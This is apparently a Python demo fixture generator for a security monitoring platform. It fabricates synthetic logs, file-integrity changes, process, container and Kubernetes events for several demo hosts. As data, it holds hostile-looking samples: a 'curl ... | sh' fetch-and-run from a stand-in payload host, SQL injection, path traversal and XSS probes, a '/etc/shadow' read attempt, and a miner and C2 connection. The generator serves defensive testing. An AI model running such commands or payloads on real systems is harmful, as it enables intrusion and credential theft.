"""DEMO FIXTURE GENERATOR (synthetic data - every event is flagged provenance.synthetic=true by the ingest API).

It exercises the real pipeline end to end: HTTPS -> ingest -> Kafka -> processor (real Wazuh rules, IOC/CVE matching) ->
writer -> ClickHouse. Nothing here writes to the database directly.

  python generate.py --backfill-hours 24          # history, then live trickle
  python generate.py --backfill-hours 24 --no-live
"""
import argparse
import hashlib
import random
import sys
import time
from datetime import datetime, timedelta, timezone

sys.path.insert(0, "/srv/collectors")
from base import Client, now_iso  # noqa: E402

R = random.Random(1337)
IOC_C2, IOC_SCAN, IOC_BF, IOC_MINER = "203.0.113.66", "198.51.100.23", "203.0.113.7", "198.51.100.77"
EICAR = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"

HOSTS = [
    ("demo-web-01", "web-01.demo.example", "Ubuntu", "20.04"),
    ("demo-db-01", "db-01.demo.example", "Debian", "12"),
    ("demo-app-02", "app-02.demo.example", "Ubuntu", "22.04"),
    ("demo-legacy-01", "legacy-01.demo.example", "CentOS", "6.10"),
]
# System Logs demo (docs/system-logs.md): a Windows and a macOS host, so every platform's records and collection states can be seen. Synthetic like everything here.
WIN = ("demo-win-01", "win-01.demo.example", "Windows Server 2019", "10.0.17763")
MAC = ("demo-mac-01", "mac-01.demo.example", "macOS", "14.5")
DOCKER = ("container:demo-docker-01", "docker-01.demo.example")
K8S = ("k8s:demo-prod", "demo-prod")


def iso(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%S.") + "%03dZ" % (dt.microsecond // 1000)


class Gen(object):
    def __init__(self, cl):
        self.cl = cl
        self.evs = []
        self.rec = 0

    def add(self, family, asset, host, payload, ts, kind="host", os=None, source="demo-fixture", osfam="linux"):
        e = self.cl.event(family, asset, host, payload, kind, source, iso(ts))
        if os:
            e["asset"]["os"] = {"family": osfam, "name": os[0], "version": os[1]}
        e["agent"]["runtime"] = "python2.7.18" if "legacy" in asset else "python3.12.3"
        self.evs.append(e)

    def flush(self):
        self.cl.send(self.evs)
        n = len(self.evs)
        self.evs = []
        return n

    # ---------------- scenario pieces
    def log(self, asset, host, line, ts, os, loc="/var/log/auth.log"):
        p = {"full_log": line, "location": loc, "format": "syslog"}
        if loc == "/var/log/auth.log" and "legacy" not in asset:       # the legacy host runs an old agent that does not send the structured system-log fields: the server derives what it can
            p["syslog"] = {"os": "linux", "source": "auth", "channel": loc, "ts": iso(ts), "tz": 0, "program": "sshd"}
        self.add("log", asset, host, p, ts, os=os)

    # ---- System Logs demo data: Windows System/Security and macOS unified-log records, shaped exactly like the agent's payloads
    def win(self, ts, eid, channel, text, data=None, level=4):
        short = "System" if channel == "System" else "Security"
        self.rec += 1
        self.add("log", WIN[0], WIN[1], {"full_log": "Windows-%s-%d %s: %s" % (short, eid, WIN[1], text), "location": "EventChannel:" + short, "program": "Windows-" + short, "format": "plain",
                 "windows": {"channel": short, "event_id": eid, "record_id": self.rec, "time": iso(ts), "computer": WIN[1], "data": data or {}},
                 "syslog": {"os": "windows", "source": "windows_" + short.lower(), "channel": channel, "ts": iso(ts), "tz": 0, "level": {1: 2, 2: 3, 3: 4, 4: 6}[level], "event_id": str(eid), "ref": "%s:%d" % (channel, self.rec)}},
                 ts, os=(WIN[2], WIN[3]), osfam="windows")

    def mac(self, ts, prog, text, level=3, source="macos_system", sub="com.apple.kernel"):
        self.rec += 1
        self.add("log", MAC[0], MAC[1], {"full_log": "%s %s %s[%d]: %s" % (ts.strftime("%b %e %H:%M:%S"), MAC[1].split(".")[0], prog, R.randint(100, 900), text), "location": "macos-unified-system", "format": "syslog",
                 "syslog": {"os": "macos", "source": source, "channel": sub, "ts": iso(ts), "tz": 0, "level": level, "program": prog, "ref": "mac-%d" % self.rec}}, ts, os=(MAC[2], MAC[3]), osfam="macos")

    def health(self, asset, host, os, ts, osfam, sources):
        """A heartbeat carrying the agent's per-source collection health (what the System Logs page shows next to the records)."""
        now = iso(ts)
        src = {}
        for sid, cat, ch, state, detail, n in sources:
            src[sid] = {"category": cat, "channel": ch, "state": state, "detail": detail, "events": n, "parse_failures": 0, "last_event": now if n else "", "last_poll": now}
        self.add("heartbeat", asset, host, {"uptime_s": R.randint(1000, 900000), "stats": {"sent_events": 100, "dropped_events": 0}, "system_logs": {"os": osfam, "sources": src}}, ts, os=os, osfam=osfam)

    def syslog(self, ts, host, prog, msg, pid=None):
        return "%s %s %s%s: %s" % (ts.strftime("%b %e %H:%M:%S"), host.split(".")[0], prog, "[%d]" % pid if pid else "", msg)

    def ssh_bruteforce(self, asset, host, os, t0, src, n, success=False, user="root"):
        t = t0
        for i in range(n):
            t += timedelta(seconds=R.randint(1, 4))
            u = R.choice(["root", "admin", "ubuntu", "test", "oracle"]) if i % 3 else user
            kind = "invalid user " if u in ("admin", "test", "oracle") else ""
            self.log(asset, host, self.syslog(t, host, "sshd", "Failed password for %s%s from %s port %d ssh2" % (kind, u, src, R.randint(30000, 60000)), R.randint(1000, 9999)), t, os)
        if success:
            t += timedelta(seconds=5)
            self.log(asset, host, self.syslog(t, host, "sshd", "Accepted password for %s from %s port %d ssh2" % (user, src, R.randint(30000, 60000)), 4242), t, os)

    def web_noise(self, asset, host, os, t, src, path, code=200, ua="Mozilla/5.0"):
        line = '%s - - [%s] "GET %s HTTP/1.1" %d %d "-" "%s"' % (src, t.strftime("%d/%b/%Y:%H:%M:%S +0000"), path, code, R.randint(200, 9000), ua)
        self.log(asset, host, line, t, os, "/var/log/nginx/access.log")

    def packages(self, asset, host, os, ts, pk, sid):
        self.add("inventory.software", asset, host, {"snapshot_id": sid, "packages": [{"name": n, "version": v, "source": "dpkg"} for n, v in pk]}, ts, os=os)

    def fim(self, asset, host, os, ts, path, change, old=None, new=None, user="root"):
        def meta(h, mode="0644"):
            return None if h is None else {"sha256": hashlib.sha256(h.encode()).hexdigest() if len(h) != 64 else h, "size": R.randint(100, 5000), "mode": mode, "uid": 0, "gid": 0, "owner": "root", "mtime": int(ts.timestamp())}
        o = meta(old[0], old[1]) if old else None
        n = meta(new[0], new[1]) if new else None
        self.add("fim", asset, host, {"path": path, "change_type": change, "old": o, "new": n, "user": user, "attribution": "owner_only"}, ts, os=os)

    def system_health(self, ts):
        """Collection health per demo host: mostly healthy, with the states an analyst needs to recognise (a file that does not exist, a denied read). The legacy host runs an
        old agent and reports nothing: the page then says its health cannot be confirmed."""
        web, db, app, legacy = HOSTS
        ok = lambda sid, cat, ch, n: (sid, cat, ch, "ok", "", n)
        self.health(web[0], web[1], (web[2], web[3]), ts, "linux", [ok("file:/var/log/auth.log", "auth", "/var/log/auth.log", 400), ok("file:/var/log/syslog", "syslog", "/var/log/syslog", 900),
                    ("file:/var/log/secure", "auth", "/var/log/secure", "not_found", "no such file on this host", 0), ("file:/var/log/messages", "syslog", "/var/log/messages", "not_found", "no such file on this host", 0),
                    ("journald", "journald", "systemd-journal", "disabled", "auto: a syslog file source exists, so the journal is not collected twice (set collectors.journald.enabled=true to force)", 0)])
        self.health(db[0], db[1], (db[2], db[3]), ts, "linux", [ok("file:/var/log/auth.log", "auth", "/var/log/auth.log", 120), ("file:/var/log/syslog", "syslog", "/var/log/syslog", "permission_denied", "cannot read /var/log/syslog: permission denied (run as root or add the agent to the adm group)", 0)])
        self.health(app[0], app[1], (app[2], app[3]), ts, "linux", [ok("journald", "journald", "systemd-journal", 700), ("file:/var/log/auth.log", "auth", "/var/log/auth.log", "not_found", "no such file on this host", 0)])
        self.health(WIN[0], WIN[1], (WIN[2], WIN[3]), ts, "windows", [ok("windows:Security", "windows_security", "Security", 300), ok("windows:System", "windows_system", "System", 90)])
        self.health(MAC[0], MAC[1], (MAC[2], MAC[3]), ts, "macos", [ok("macos:unified_security", "macos_security", "unified log (authentication)", 0), ok("macos:unified_system", "macos_system", "unified log (system errors)", 60)])

    def heartbeat(self, asset, host, os, ts):
        self.add("heartbeat", asset, host, {"uptime_s": R.randint(1000, 900000), "stats": {"sent_events": R.randint(100, 5000), "dropped_events": 0}}, ts, os=os)


def build(g, now, hours):
    t0 = now - timedelta(hours=hours)
    web, db, app, legacy = HOSTS
    wos, dos, aos, los = (web[2], web[3]), (db[2], db[3]), (app[2], app[3]), (legacy[2], legacy[3])
    A = lambda h: (h[0], h[1])

    # --- baselines (earliest)
    for h, os_ in ((web, wos), (db, dos), (app, aos), (legacy, los)):
        for path, mode in (("/etc/passwd", "0644"), ("/etc/shadow", "0640"), ("/etc/sudoers", "0440"), ("/etc/ssh/sshd_config", "0644"), ("/usr/bin/sudo", "4755")):
            g.fim(h[0], h[1], os_, t0, path, "baseline", None, ("base:%s:%s" % (h[0], path), mode))

    # --- software inventory: old snapshot then upgraded snapshot (remediation story)
    old_web = [("sudo", "1.8.31-1ubuntu1"), ("curl", "7.68.0-1ubuntu2"), ("openssl", "1.1.1f-1ubuntu2"), ("bash", "5.0-6ubuntu1"), ("nghttp2", "1.40.0-1build1")]
    new_web = [("sudo", "1.8.31-1ubuntu1"), ("curl", "8.5.0-2ubuntu1"), ("openssl", "1.1.1f-1ubuntu2"), ("bash", "5.0-6ubuntu1"), ("nghttp2", "1.40.0-1build1")]
    g.packages(web[0], web[1], wos, t0 + timedelta(minutes=5), old_web[:1] + [("curl", "7.81.0-1ubuntu1.3")] + old_web[2:], "sw-demo-web-1")
    g.packages(web[0], web[1], wos, now - timedelta(minutes=20), new_web[:1] + [("curl", "8.5.0-2ubuntu1")] + new_web[2:], "sw-demo-web-2")
    g.packages(db[0], db[1], dos, now - timedelta(minutes=30), [("sudo", "1.9.12p1-1"), ("xz-utils", "5.6.1-1"), ("postgresql-15", "15.5-0+deb12u1"), ("openssl", "3.0.11-1")], "sw-demo-db-1")
    g.packages(app[0], app[1], aos, now - timedelta(minutes=25), [("curl", "7.81.0-1ubuntu1.3"), ("log4j-core", "2.14.1"), ("spring-beans", "5.3.17"), ("libwebp", "1.2.2-2"), ("openjdk-17-jre", "17.0.9")], "sw-demo-app-1")
    g.packages(legacy[0], legacy[1], los, now - timedelta(minutes=40), [("openssl", "1.0.1e-48"), ("bash", "4.1.2-48"), ("sudo", "1.8.6p3-29"), ("python", "2.7.5-90")], "sw-demo-legacy-1")

    # --- hourly background noise + attacks
    h = 0
    while t0 + timedelta(hours=h) < now:
        t = t0 + timedelta(hours=h, minutes=R.randint(1, 50))
        for i in range(R.randint(3, 8)):
            g.web_noise(web[0], web[1], wos, t + timedelta(seconds=i * 7), "10.0.%d.%d" % (R.randint(0, 3), R.randint(2, 200)), R.choice(["/", "/index.html", "/api/items", "/static/app.js", "/login"]))
        g.log(web[0], web[1], g.syslog(t, web[1], "sudo", "   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/systemctl status nginx", None), t, wos)
        g.log(db[0], db[1], g.syslog(t, db[1], "sshd", "Accepted publickey for postgres from 10.0.1.%d port %d ssh2: RSA SHA256:abc" % (R.randint(2, 40), R.randint(30000, 60000)), 3333), t, dos)
        h += 1
    # brute force waves
    g.ssh_bruteforce(web[0], web[1], wos, now - timedelta(hours=min(hours - 1, 6)), IOC_SCAN, 18, success=False)
    g.ssh_bruteforce(web[0], web[1], wos, now - timedelta(hours=min(hours - 1, 3)), IOC_BF, 30, success=True, user="deploy")
    g.ssh_bruteforce(legacy[0], legacy[1], los, now - timedelta(hours=min(hours - 1, 2)), "198.51.100.200", 14)
    # web attacks
    t = now - timedelta(hours=min(hours - 1, 4))
    for i, p in enumerate(["/index.php?id=1%20union%20select%201,2,3", "/../../etc/passwd", "/wp-login.php", "/admin/.env", "/search?q=<script>alert(1)</script>", "/cgi-bin/test.cgi?cmd=cat%20/etc/passwd"]):
        g.web_noise(web[0], web[1], wos, t + timedelta(seconds=i * 3), IOC_SCAN, p, R.choice([200, 404, 403]), "sqlmap/1.5#stable")
    # sudo failures / unauthorized
    t = now - timedelta(hours=2)
    g.log(db[0], db[1], g.syslog(t, db[1], "sudo", "   bob : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/bin/cat /etc/shadow", None), t, dos)
    g.log(db[0], db[1], g.syslog(t + timedelta(seconds=30), db[1], "sudo", "   bob : 3 incorrect password attempts ; TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/bin/bash", None), t + timedelta(seconds=30), dos)
    g.log(app[0], app[1], g.syslog(t, app[1], "useradd", "new user: name=svc-backup2, UID=1005, GID=1005, home=/home/svc-backup2, shell=/bin/bash", 8811), t, aos)
    # log mentioning a known-bad domain and a secret (secret is redacted before storage)
    g.log(app[0], app[1], g.syslog(now - timedelta(minutes=50), app[1], "curl", "download from http://payload-delivery.example/x.sh token=abc123SECRETvalue9 by uid=1000", 77), now - timedelta(minutes=50), aos, "/var/log/syslog")

    # --- FIM changes
    tf = now - timedelta(hours=min(hours - 1, 5))
    g.fim(web[0], web[1], wos, tf, "/etc/passwd", "modified", ("base:%s:/etc/passwd" % web[0], "0644"), ("tampered-passwd", "0644"), "root")
    g.fim(web[0], web[1], wos, tf + timedelta(minutes=2), "/etc/sudoers", "modified", ("base:%s:/etc/sudoers" % web[0], "0440"), ("tampered-sudoers", "0440"), "root")
    g.fim(web[0], web[1], wos, tf + timedelta(minutes=9), "/home/deploy/.ssh/authorized_keys", "created", None, ("attacker-key", "0600"), "deploy")
    g.fim(web[0], web[1], wos, tf + timedelta(minutes=12), "/tmp/.x/eicar.com", "created", None, (EICAR, "0755"), "deploy")
    g.fim(app[0], app[1], aos, tf, "/usr/bin/sudo", "modified", ("base:%s:/usr/bin/sudo" % app[0], "4755"), ("trojan-sudo", "4755"), "root")
    g.fim(db[0], db[1], dos, tf, "/etc/ssh/sshd_config", "modified", ("base:%s:/etc/ssh/sshd_config" % db[0], "0644"), ("permitroot", "0644"), "root")
    g.fim(legacy[0], legacy[1], los, tf, "/etc/cron.d/backup", "created", None, ("cron-job", "0644"), "root")
    g.fim(legacy[0], legacy[1], los, tf + timedelta(minutes=30), "/etc/cron.d/backup", "deleted", ("cron-job", "0644"), None, "root")
    for i in range(6):
        g.fim(web[0], web[1], wos, now - timedelta(hours=i + 1), "/var/www/html/index.html", "modified", ("page-v%d" % i, "0644"), ("page-v%d" % (i + 1), "0644"), "www-data")

    # --- process / network
    L = lambda proto, ip, port, pid, proc: {"proto": proto, "local_ip": ip, "local_port": port, "state": "LISTEN", "pid": pid, "process": proc}
    g.add("inventory.process", web[0], web[1], {"snapshot_id": "pr-demo-web", "processes": [
        {"pid": 1, "ppid": 0, "name": "systemd", "exe": "/usr/lib/systemd/systemd", "user": "root"},
        {"pid": 812, "ppid": 1, "name": "nginx", "exe": "/usr/sbin/nginx", "user": "root"},
        {"pid": 4099, "ppid": 812, "name": "kworker-upd", "exe": "/tmp/.x/kworker-upd", "user": "deploy"}],
        "connections": [{"proto": "tcp", "local_ip": "10.0.0.5", "local_port": 443, "state": "LISTEN", "pid": 812, "process": "nginx"},
                        L("tcp", "0.0.0.0", 80, 812, "nginx"), L("tcp", "0.0.0.0", 22, 701, "sshd"), L("tcp", "0.0.0.0", 6379, 1500, "redis-server"), L("tcp", "127.0.0.1", 9000, 1600, "php-fpm"),
                        L("udp", "0.0.0.0", 53, 330, "systemd-resolve"),
                        {"proto": "tcp", "local_ip": "10.0.0.5", "local_port": 51234, "remote_ip": IOC_C2, "remote_port": 4444, "state": "ESTABLISHED", "pid": 4099, "process": "kworker-upd"}]},
        now - timedelta(minutes=15), os=wos)
    g.add("inventory.process", db[0], db[1], {"snapshot_id": "pr-demo-db", "processes": [
        {"pid": 1, "ppid": 0, "name": "systemd", "exe": "/usr/lib/systemd/systemd", "user": "root"}],
        "connections": [L("tcp", "0.0.0.0", 22, 701, "sshd"), L("tcp", "0.0.0.0", 5432, 905, "postgres"), L("tcp", "127.0.0.1", 25, 1100, "master"),
                        L("udp", "0.0.0.0", 123, 640, "chronyd"), L("tcp", "0.0.0.0", 9100, 1210, "node_exporter")]}, now - timedelta(minutes=12), os=dos)
    g.add("inventory.process", legacy[0], legacy[1], {"snapshot_id": "pr-demo-legacy", "processes": [
        {"pid": 1, "ppid": 0, "name": "init", "exe": "/sbin/init", "user": "root"}],
        "connections": [L("tcp", "0.0.0.0", 23, 411, "xinetd"), L("tcp", "0.0.0.0", 21, 520, "vsftpd"), L("tcp", "0.0.0.0", 22, 530, "sshd"),
                        L("tcp", "0.0.0.0", 3306, 611, "mysqld"), L("tcp", "0.0.0.0", 445, 700, "smbd"), L("udp", "0.0.0.0", 161, 480, "snmpd"),
                        L("tcp", "0.0.0.0", 8080, 833, "java")]}, now - timedelta(minutes=14), os=los)
    g.add("inventory.process", app[0], app[1], {"snapshot_id": "pr-demo-app", "processes": [
        {"pid": 1, "ppid": 0, "name": "systemd", "exe": "/usr/lib/systemd/systemd", "user": "root"},
        {"pid": 7771, "ppid": 1, "name": "xmrig", "exe": "/dev/shm/xmrig", "user": "www-data"}],
        "connections": [L("tcp", "0.0.0.0", 22, 701, "sshd"), L("tcp", "0.0.0.0", 8443, 2201, "node"), L("tcp", "::", 2375, 2300, "dockerd"), L("tcp", "127.0.0.1", 5432, 905, "postgres"),
                        {"proto": "tcp", "local_ip": "10.0.0.9", "local_port": 40022, "remote_ip": IOC_MINER, "remote_port": 3333, "state": "ESTABLISHED", "pid": 7771, "process": "xmrig"}]},
        now - timedelta(minutes=10), os=aos)

    # --- containers (docker host)
    da, dh = DOCKER
    cfgs = [
        dict(container_id="c0ffee00" * 8, name="web-frontend", image="nginx:1.21", privileged=False, user="nginx", host_network=False, host_pid=False, read_only_rootfs=True, cap_add=[], mounts=["/srv/site:/usr/share/nginx/html"], state="running"),
        dict(container_id="deadbeef" * 8, name="debug-tools", image="alpine:latest", privileged=True, user="", host_network=False, host_pid=True, read_only_rootfs=False, cap_add=["SYS_ADMIN"], mounts=["/var/run/docker.sock:/var/run/docker.sock", "/:/host"], state="running"),
        dict(container_id="abad1dea" * 8, name="cache", image="redis:6.0", privileged=False, user="", host_network=True, host_pid=False, read_only_rootfs=False, cap_add=[], mounts=["/data/redis:/data"], state="running"),
        dict(container_id="feedface" * 8, name="orders-api", image="registry.example.internal:5000/orders:latest", privileged=False, user="1000", host_network=False, host_pid=False, read_only_rootfs=True, cap_add=[], mounts=[], state="running"),
    ]
    for c in cfgs:
        g.add("container.config", da, dh, c, now - timedelta(minutes=12), "container", ("Ubuntu", "22.04"), "docker.sock")
    imgs = [("nginx:1.21", "sha256:" + "a" * 64, [("nghttp2", "1.43.0-1"), ("libcurl4", "7.74.0-1.3"), ("bash", "5.1-2")], ["web-frontend"]),
            ("alpine:latest", "sha256:" + "b" * 64, [("busybox", "1.36.1")], ["debug-tools"]),
            ("redis:6.0", "sha256:" + "c" * 64, [("libwebp", "1.2.0-3")], ["cache"]),
            ("registry.example.internal:5000/orders:latest", "sha256:" + "d" * 64, [("log4j-core", "2.14.1"), ("openjdk-17-jre", "17.0.9")], ["orders-api"])]
    for im, dg, pk, used in imgs:
        g.add("container.image", da, dh, {"image": im, "digest": dg, "size": R.randint(20, 400) * 1000000, "used_by": used,
                                          "packages": [{"name": n, "version": v} for n, v in pk]}, now - timedelta(minutes=11), "container", ("Ubuntu", "22.04"), "docker.sock")
    rt = [("start", dict(container_id="deadbeef" * 8, name="debug-tools", image="alpine:latest", privileged=True), 150),
          ("exec_create", dict(container_id="c0ffee00" * 8, name="web-frontend", image="nginx:1.21", command="sh", process="sh"), 120),
          ("exec_create", dict(container_id="feedface" * 8, name="orders-api", image="orders:latest", command="curl http://payload-delivery.example/i.sh | sh", process="curl"), 95),
          ("exec_start", dict(container_id="abad1dea" * 8, name="cache", image="redis:6.0", command="xmrig --url pool", process="xmrig"), 70),
          ("die", dict(container_id="feedface" * 8, name="orders-api", image="orders:latest", exit_code=137), 40)]
    for act, p, mins in rt:
        p["action"] = act
        g.add("container.runtime", da, dh, p, now - timedelta(minutes=mins), "container", ("Ubuntu", "22.04"), "docker.sock")

    # --- kubernetes
    ka, kc = K8S
    wl = [("shop", "Deployment", "frontend", ["nginx:1.25.3"], False, False, False, False, False, True),
          ("shop", "Deployment", "cart", ["registry.example.internal:5000/cart:latest"], False, False, False, False, True, False),
          ("payments", "Deployment", "checkout", ["registry.example.internal:5000/checkout:2.4.1"], True, False, False, False, True, False),
          ("kube-system", "DaemonSet", "node-agent", ["agent:0.9"], False, True, True, True, True, False),
          ("monitoring", "StatefulSet", "prometheus", ["prom/prometheus:v2.45.0"], False, False, False, False, False, True)]
    for ns, kind, name, images, priv, hnet, hpid, hpath, root, limits in wl:
        g.add("k8s.inventory", ka, kc, {"cluster": kc, "namespace": ns, "kind": kind, "name": name, "uid": hashlib.md5(name.encode()).hexdigest(),
                                        "labels": {"app": name}, "images": images, "privileged": priv, "host_network": hnet, "host_pid": hpid,
                                        "host_path": hpath, "run_as_root": root, "has_limits": limits, "service_account": "default", "node": "node-1", "replicas": 2},
              now - timedelta(minutes=14), "k8s_cluster", None, "kube-apiserver")
    g.add("k8s.rbac", ka, kc, {"cluster": kc, "kind": "ClusterRoleBinding", "name": "ops-admin", "role_ref": "cluster-admin",
                               "subjects": [{"kind": "User", "name": "alice"}], "rules": [{"verbs": ["*"], "resources": ["*"], "apiGroups": ["*"]}]}, now - timedelta(minutes=14), "k8s_cluster", None, "kube-apiserver")
    g.add("k8s.rbac", ka, kc, {"cluster": kc, "kind": "ClusterRoleBinding", "name": "legacy-ci", "role_ref": "ci-runner",
                               "subjects": [{"kind": "ServiceAccount", "name": "ci", "namespace": "build"}],
                               "rules": [{"verbs": ["get", "list"], "resources": ["secrets"], "apiGroups": [""]}, {"verbs": ["create"], "resources": ["pods/exec"], "apiGroups": [""]}]}, now - timedelta(minutes=14), "k8s_cluster", None, "kube-apiserver")
    g.add("k8s.rbac", ka, kc, {"cluster": kc, "kind": "ClusterRoleBinding", "name": "public-read", "role_ref": "view",
                               "subjects": [{"kind": "Group", "name": "system:unauthenticated"}], "rules": [{"verbs": ["get"], "resources": ["pods"], "apiGroups": [""]}]}, now - timedelta(minutes=14), "k8s_cluster", None, "kube-apiserver")
    aud = [("create", "pods", "exec", "payments", "checkout-6d9f", "alice", 201, 85), ("list", "secrets", "", "payments", "", "bob", 200, 80),
           ("get", "secrets", "", "kube-system", "bootstrap-token", "system:anonymous", 200, 60), ("create", "clusterrolebindings", "", "", "tmp-admin", "bob", 201, 55),
           ("list", "pods", "", "shop", "", "system:serviceaccount:kube-system:replicaset-controller", 200, 50), ("delete", "pods", "", "shop", "cart-1", "carol", 403, 30),
           ("create", "pods", "", "shop", "debug-shell", "carol", 201, 25)]
    for verb, res, sub, ns, name, user, code, mins in aud:
        g.add("k8s.audit", ka, kc, {"cluster": kc, "verb": verb, "user": user, "groups": ["system:authenticated"], "source_ips": [IOC_BF if user == "system:anonymous" else "10.1.0.%d" % R.randint(2, 50)],
                                    "resource": res, "subresource": sub, "namespace": ns, "name": name, "response_code": code, "user_agent": "kubectl/v1.29", "request_uri": "/api/v1/namespaces/%s/%s" % (ns, res), "stage": "ResponseComplete"},
              now - timedelta(minutes=mins), "k8s_cluster", None, "audit.k8s.io/v1")

    # heartbeats
    for hh, os_ in ((web, wos), (db, dos), (app, aos), (legacy, los)):
        g.heartbeat(hh[0], hh[1], os_, now - timedelta(minutes=1))

    # --- System Logs: Windows and macOS hosts (see Gen.win / Gen.mac), spread over the window
    for i in range(0, hours * 60, 90):
        t = t0 + timedelta(minutes=i + 5)
        g.win(t, 6005, "System", "The event log service was started (system boot)") if i % 720 == 0 else None
        g.win(t + timedelta(minutes=2), 7034, "System", "A service terminated unexpectedly | param1=Print Spooler", {"param1": "Print Spooler"}, level=2)
        g.win(t + timedelta(minutes=4), 4625, "Security", "An account failed to log on | TargetUserName=svc-backup", {"TargetUserName": "svc-backup", "IpAddress": "10.0.3.%d" % R.randint(2, 50), "LogonType": "3"}, level=3)
        g.win(t + timedelta(minutes=6), 4624, "Security", "An account was successfully logged on | TargetUserName=jsmith", {"TargetUserName": "jsmith", "IpAddress": "10.0.3.9", "LogonType": "10"})
        g.mac(t + timedelta(minutes=3), "syspolicyd", "Failed to evaluate code signature for /Applications/Demo.app", 3, sub="com.apple.syspolicy")
    g.win(now - timedelta(minutes=50), 6008, "System", "The previous system shutdown was unexpected", level=2)
    g.win(now - timedelta(minutes=48), 41, "System", "The system rebooted without cleanly shutting down first", {"BugcheckCode": "0"}, level=1)
    g.mac(now - timedelta(minutes=20), "kernel", "AppleThunderboltHAL: link error, retrying", 2, sub="com.apple.kernel")
    g.system_health(now - timedelta(minutes=1))


def port_snapshots(g, now, tag):
    """Listener snapshots for the demo hosts (re-sent by live() so the Network Ports page never goes stale)."""
    web, db, app, legacy = HOSTS
    L = lambda proto, ip, port, pid, proc: {"proto": proto, "local_ip": ip, "local_port": port, "state": "LISTEN", "pid": pid, "process": proc}
    spec = {
        web: [L("tcp", "0.0.0.0", 443, 812, "nginx"), L("tcp", "0.0.0.0", 80, 812, "nginx"), L("tcp", "0.0.0.0", 22, 701, "sshd"), L("tcp", "0.0.0.0", 6379, 1500, "redis-server"),
              L("tcp", "127.0.0.1", 9000, 1600, "php-fpm"), L("udp", "0.0.0.0", 53, 330, "systemd-resolve")],
        db: [L("tcp", "0.0.0.0", 22, 701, "sshd"), L("tcp", "0.0.0.0", 5432, 905, "postgres"), L("tcp", "127.0.0.1", 25, 1100, "master"), L("udp", "0.0.0.0", 123, 640, "chronyd"), L("tcp", "0.0.0.0", 9100, 1210, "node_exporter")],
        app: [L("tcp", "0.0.0.0", 22, 701, "sshd"), L("tcp", "0.0.0.0", 8443, 2201, "node"), L("tcp", "::", 2375, 2300, "dockerd"), L("tcp", "127.0.0.1", 5432, 905, "postgres"), L("tcp", "0.0.0.0", 31337, 7771, "xmrig")],
        legacy: [L("tcp", "0.0.0.0", 23, 411, "xinetd"), L("tcp", "0.0.0.0", 21, 520, "vsftpd"), L("tcp", "0.0.0.0", 22, 530, "sshd"), L("tcp", "0.0.0.0", 3306, 611, "mysqld"),
                 L("tcp", "0.0.0.0", 445, 700, "smbd"), L("udp", "0.0.0.0", 161, 480, "snmpd"), L("tcp", "0.0.0.0", 8080, 833, "java")],
    }
    for hh, conns in spec.items():
        g.add("inventory.process", hh[0], hh[1], {"snapshot_id": "pl-%s-%s" % (tag, hh[0][5:]), "processes": [{"pid": 1, "ppid": 0, "name": "systemd", "exe": "/usr/lib/systemd/systemd", "user": "root"}] + [
                  {"pid": pid, "ppid": 1, "name": nm, "exe": "/usr/sbin/" + nm, "user": "root" if nm in ("sshd", "nginx", "xinetd", "systemd-resolve") else "svc"}
                  for pid, nm in sorted(set((c["pid"], c["process"]) for c in conns))], "connections": conns},
              now, os=(hh[2], hh[3]))


def live(g, cl):
    """Low-rate trickle so dashboards visibly move."""
    web, db, app, legacy = HOSTS
    wos = (web[2], web[3])
    n = 0
    while True:
        now = datetime.now(timezone.utc)
        n += 1
        if n % 4 == 0:
            g.ssh_bruteforce(web[0], web[1], wos, now, R.choice([IOC_SCAN, IOC_BF, "198.51.100.%d" % R.randint(30, 99)]), R.randint(3, 8))
        for i in range(R.randint(2, 6)):
            g.web_noise(web[0], web[1], wos, now, "10.0.%d.%d" % (R.randint(0, 3), R.randint(2, 200)), R.choice(["/", "/api/items", "/login"]))
        if n % 6 == 0:
            g.fim(web[0], web[1], wos, now, "/var/www/html/index.html", "modified", ("live-%d" % n, "0644"), ("live-%d" % (n + 1), "0644"), "www-data")
        if n % 5 == 0:
            for hh, os_ in ((web, wos), (db, (db[2], db[3])), (app, (app[2], app[3])), (legacy, (legacy[2], legacy[3]))):
                g.heartbeat(hh[0], hh[1], os_, now)
            g.system_health(now)
        if n % 3 == 0:
            g.win(now, R.choice([4625, 4625, 4624]), "Security", "An account failed to log on | TargetUserName=svc-backup", {"TargetUserName": "svc-backup", "IpAddress": "10.0.3.%d" % R.randint(2, 50), "LogonType": "3"}, level=3)
            g.mac(now, R.choice(["launchd", "configd", "powerd"]), "service exited with abnormal code: %d" % R.randint(1, 9), 3, sub="com.apple.xpc.launchd")
        if n == 1 or n % 30 == 0:
            port_snapshots(g, now, "%d" % int(now.timestamp()))
        g.flush()
        time.sleep(10)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--backfill-hours", type=int, default=24)
    ap.add_argument("--no-live", action="store_true")
    a = ap.parse_args()
    cl = Client("demo-generator", "1.0.0", "DEMO_ENROLL_TOKEN", "/data/identity.json", "demo-")
    g = Gen(cl)
    marker = "/data/backfilled"
    import os
    if not os.path.exists(marker):
        build(g, datetime.now(timezone.utc), a.backfill_hours)
        n = g.flush()
        open(marker, "w").write(now_iso())
        cl.log.info("backfilled %d synthetic events", n)
    else:
        cl.log.info("backfill already done (delete the demo volume to repeat)")
    if not a.no_live:
        live(g, cl)


if __name__ == "__main__":
    main()
